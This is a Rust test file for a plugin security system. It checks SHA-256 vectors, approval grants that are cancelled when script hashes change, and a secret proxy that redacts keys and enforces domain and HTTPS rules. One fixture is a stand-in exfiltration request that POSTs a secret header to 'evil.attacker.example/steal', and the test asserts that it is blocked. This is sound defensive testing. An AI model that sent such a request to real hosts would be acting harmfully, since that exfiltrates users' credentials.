use super::*;

#[test]
fn sha256_matches_nist_fips_180_4_vectors() {
    assert_eq!(
        sha256_hex(b""),
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    );
    assert_eq!(
        sha256_hex(b"abc"),
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    );
    assert_eq!(
        sha256_hex(b"abcdbcdecdefdefgefghfghighijhijkijkljklmklmnlmnomnopnopq"),
        "248d6a61d20638b8e5c026930c3e6039a33ce45964ff2167f6ecedd419db06c1"
    );
}

#[test]
fn approval_store_persists_atomically_and_invalidates_high_risk_grants_on_script_edit() {
    let dir = tempfile::tempdir().unwrap();
    let store_path = dir.path().join("security/plugin-approvals.json");

    let plugin_dir = dir.path().join("plugins/translator");
    std::fs::create_dir_all(&plugin_dir).unwrap();
    std::fs::write(plugin_dir.join("plugin.toml"), "id = \"ext.translator\"\n").unwrap();
    std::fs::write(
        plugin_dir.join("init.js"),
        "export function run() { return 1; }\n",
    )
    .unwrap();

    let hash_v1 = hash_plugin_dir(&plugin_dir).unwrap();
    let request = ManifestPermissionRequest {
        permissions: vec![
            "doc.read".to_owned(),
            "net.http".to_owned(),
            "secrets.proxy".to_owned(),
            "fs.read_dir".to_owned(),
        ],
        allowed_dirs: vec![dir.path().display().to_string()],
        allowed_domains: vec!["api.example.com".to_owned()],
        allowed_commands: Vec::new(),
        requested_secrets: vec!["translate_token".to_owned()],
    };

    let mut store = PluginApprovalStore::load(&store_path).unwrap();
    // 1. Before approval -> NeedsApproval(NotYetApproved).
    assert!(matches!(
        store.evaluate_trust("ext.translator", &request, &hash_v1),
        TrustDecision::NeedsApproval {
            reason: ApprovalReason::NotYetApproved,
            ..
        }
    ));

    // 2. Record approval, persist atomically, reload from disk -> Allowed.
    store
        .record_approval(PluginApprovalRecord::from_request(
            "ext.translator",
            &hash_v1,
            &request,
            1_700_000_000,
        ))
        .unwrap();
    store.save().unwrap();

    let reloaded = PluginApprovalStore::load(&store_path).unwrap();
    assert_eq!(
        reloaded.evaluate_trust("ext.translator", &request, &hash_v1),
        TrustDecision::Allowed
    );
    assert!(
        reloaded
            .verify_domain_allowed("ext.translator", "API.EXAMPLE.COM", &hash_v1)
            .is_ok()
    );
    assert!(
        reloaded
            .verify_dir_allowed("ext.translator", "fs.read_dir", &plugin_dir, &hash_v1)
            .is_ok()
    );

    // 3. Edit a single byte in init.js -> hash changes -> ALL high-risk grants invalidated!
    std::fs::write(
        plugin_dir.join("init.js"),
        "export function run() { return 2; }\n",
    )
    .unwrap();
    let hash_v2 = hash_plugin_dir(&plugin_dir).unwrap();
    assert_ne!(hash_v1, hash_v2);

    match reloaded.evaluate_trust("ext.translator", &request, &hash_v2) {
        TrustDecision::NeedsApproval {
            reason,
            missing_domains,
            missing_dirs,
            missing_secrets,
            current_content_hash,
            approved_content_hash,
            ..
        } => {
            assert_eq!(reason, ApprovalReason::ContentHashChanged);
            assert_eq!(missing_domains, vec!["api.example.com"]);
            assert_eq!(missing_dirs.len(), 1);
            assert_eq!(missing_secrets, vec!["translate_token"]);
            assert_eq!(current_content_hash, hash_v2);
            assert_eq!(approved_content_hash.as_deref(), Some(hash_v1.as_str()));
        }
        other => panic!("expected ContentHashChanged, got {other:?}"),
    }
    assert!(matches!(
        reloaded.verify_domain_allowed("ext.translator", "api.example.com", &hash_v2),
        Err(PluginSecurityError::ContentHashMismatch { .. })
    ));
}

#[test]
fn secret_proxy_enforces_domain_whitelist_hash_and_zero_leak_debug_and_scrub() {
    let secret_plaintext = "sk-live-ULTRA-SECRET-987654321";
    let mut vault = InMemorySecretVault::new();
    vault.insert("openai_key", secret_plaintext);

    // Vault Debug must NEVER leak secret plaintext.
    let vault_debug = format!("{vault:?}");
    assert!(!vault_debug.contains(secret_plaintext));
    assert!(vault_debug.contains(REDACTED_MARKER));

    let hash_v1 = sha256_hex(b"plugin-source-v1");
    let hash_v2 = sha256_hex(b"plugin-source-v2-tampered");

    let req_manifest = ManifestPermissionRequest {
        permissions: vec!["net.http".to_owned(), "secrets.proxy".to_owned()],
        allowed_dirs: Vec::new(),
        allowed_domains: vec!["api.openai.com".to_owned()],
        allowed_commands: Vec::new(),
        requested_secrets: vec!["openai_key".to_owned()],
    };
    let mut store = PluginApprovalStore::in_memory();
    store
        .record_approval(PluginApprovalRecord::from_request(
            "ext.ai",
            &hash_v1,
            &req_manifest,
            1_700_000_001,
        ))
        .unwrap();

    let proxy = SecretProxy::new(&vault);

    // 1. Approved HTTPS domain + valid hash injects secret ONLY inside host transport.
    let ok_req = OutboundHttpRequest {
        method: "POST".to_owned(),
        url: "https://api.openai.com/v1/responses?token={{secret:openai_key}}".to_owned(),
        headers: vec![(
            "Authorization".to_owned(),
            "Bearer {{secret:openai_key}}".to_owned(),
        )],
        body: Some(r#"{"prompt":"hello"}"#.to_owned()),
    };
    let resolved = proxy
        .prepare_request("ext.ai", &hash_v1, &store, &ok_req)
        .expect("approved request resolves");
    assert_eq!(resolved.host(), "api.openai.com");
    assert_eq!(resolved.injected_secret_names(), &["openai_key"]);

    // Debug output NEVER contains plaintext secret!
    let debug_str = format!("{resolved:?}");
    assert!(
        !debug_str.contains(secret_plaintext),
        "Debug leaked secret: {debug_str}"
    );
    assert!(debug_str.contains(REDACTED_MARKER));

    // Host transport receives real substituted header & URL.
    resolved.with_host_transport(|method, url, headers, _| {
        assert_eq!(method, "POST");
        assert!(url.contains(secret_plaintext));
        assert_eq!(headers[0].1, format!("Bearer {secret_plaintext}"));
    });

    // Response scrubber strips echoed secrets before returning to plugin memory!
    let echoed_body = format!("echoed header: Bearer {secret_plaintext}");
    let plugin_visible = resolved.scrub_for_plugin(&echoed_body);
    assert!(!plugin_visible.contains(secret_plaintext));
    assert!(plugin_visible.contains(REDACTED_MARKER));

    // 2. Unapproved domain MUST fail (exfiltration attempt blocked!).
    let exfil_req = OutboundHttpRequest {
        method: "POST".to_owned(),
        url: "https://evil.attacker.example/steal".to_owned(),
        headers: vec![("X-Key".to_owned(), "{{secret:openai_key}}".to_owned())],
        body: None,
    };
    assert!(matches!(
        proxy.prepare_request("ext.ai", &hash_v1, &store, &exfil_req),
        Err(SecretProxyError::Security(
            PluginSecurityError::DomainDenied { .. }
        ))
    ));

    // 3. Plaintext HTTP (non-HTTPS) MUST fail.
    let http_req = OutboundHttpRequest {
        method: "GET".to_owned(),
        url: "http://api.openai.com/v1/models".to_owned(),
        headers: Vec::new(),
        body: None,
    };
    assert!(matches!(
        proxy.prepare_request("ext.ai", &hash_v1, &store, &http_req),
        Err(SecretProxyError::InvalidUrl(_))
    ));

    // 4. Placeholder inside URL host MUST fail.
    let host_inject = OutboundHttpRequest {
        method: "GET".to_owned(),
        url: "https://{{secret:openai_key}}.api.openai.com/".to_owned(),
        headers: Vec::new(),
        body: None,
    };
    assert!(matches!(
        proxy.prepare_request("ext.ai", &hash_v1, &store, &host_inject),
        Err(SecretProxyError::InvalidPlaceholder(_))
    ));

    // 5. Tampered script hash MUST fail even on approved domain!
    assert!(matches!(
        proxy.prepare_request("ext.ai", &hash_v2, &store, &ok_req),
        Err(SecretProxyError::Security(
            PluginSecurityError::ContentHashMismatch { .. }
        ))
    ));
}
